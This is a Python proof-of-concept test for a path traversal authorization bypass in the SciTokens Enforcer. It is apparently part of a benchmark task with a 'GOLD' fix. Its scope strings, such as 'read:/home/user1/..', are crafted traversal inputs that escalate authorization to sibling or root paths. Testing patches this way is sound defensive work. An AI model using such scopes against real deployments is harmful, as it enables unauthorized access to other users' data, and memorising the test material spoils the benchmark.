"""PoC for CVE-2026-32727 (CWE-22) — SciTokens authorization bypass via scope path traversal.

The Enforcer normalizes the authorized path from a token's `scope`/`scp` claim with
posixpath.normpath, so a scope of `read:/home/user1/..` collapses to `/home` and
`read:/anything/..` collapses to `/` (whole resource space). An attacker who can influence
the scope sub-path thereby escapes the intended directory restriction and is authorized for
sibling/parent directories (`/home/user2`, `/etc/passwd`, ...).

The GOLD fix (`_normalize_scope_path`) rejects any `..` segment (including URL-encoded ones)
with InvalidAuthorizationResource instead of silently collapsing it.

VULNERABLE -> traversal scope normalized + grants sibling access -> POC_EXPLOIT_SUCCEEDED
PATCHED    -> InvalidAuthorizationResource raised                -> POC_BLOCKED
"""
import scitokens
from scitokens.scitokens import Enforcer, InvalidAuthorizationResource


def test_scitokens_scope_path_traversal():
    enf = scitokens.Enforcer("https://demo.scitokens.org")

    # Case 1: /home/user1/.. must not become authorization over sibling /home/user2.
    try:
        authz, norm_path = enf._check_scope("read:/home/user1/..")
    except InvalidAuthorizationResource as exc:
        print("POC_BLOCKED scope traversal rejected:", exc)
        return

    grants_sibling = Enforcer._scope_path_matches("/home/user2", norm_path)

    # Case 2: /anything/.. collapsing to root grants the entire resource space.
    try:
        _, root_norm = enf._check_scope("read:/anything/..")
        grants_root = root_norm == "/"
    except InvalidAuthorizationResource:
        grants_root = False

    if grants_sibling or grants_root:
        print(
            "POC_EXPLOIT_SUCCEEDED traversal scope authorized escape: "
            "norm=%r sibling=%s root=%s" % (norm_path, grants_sibling, grants_root)
        )
    else:
        print("POC_BLOCKED norm=%r did not grant escape" % (norm_path,))
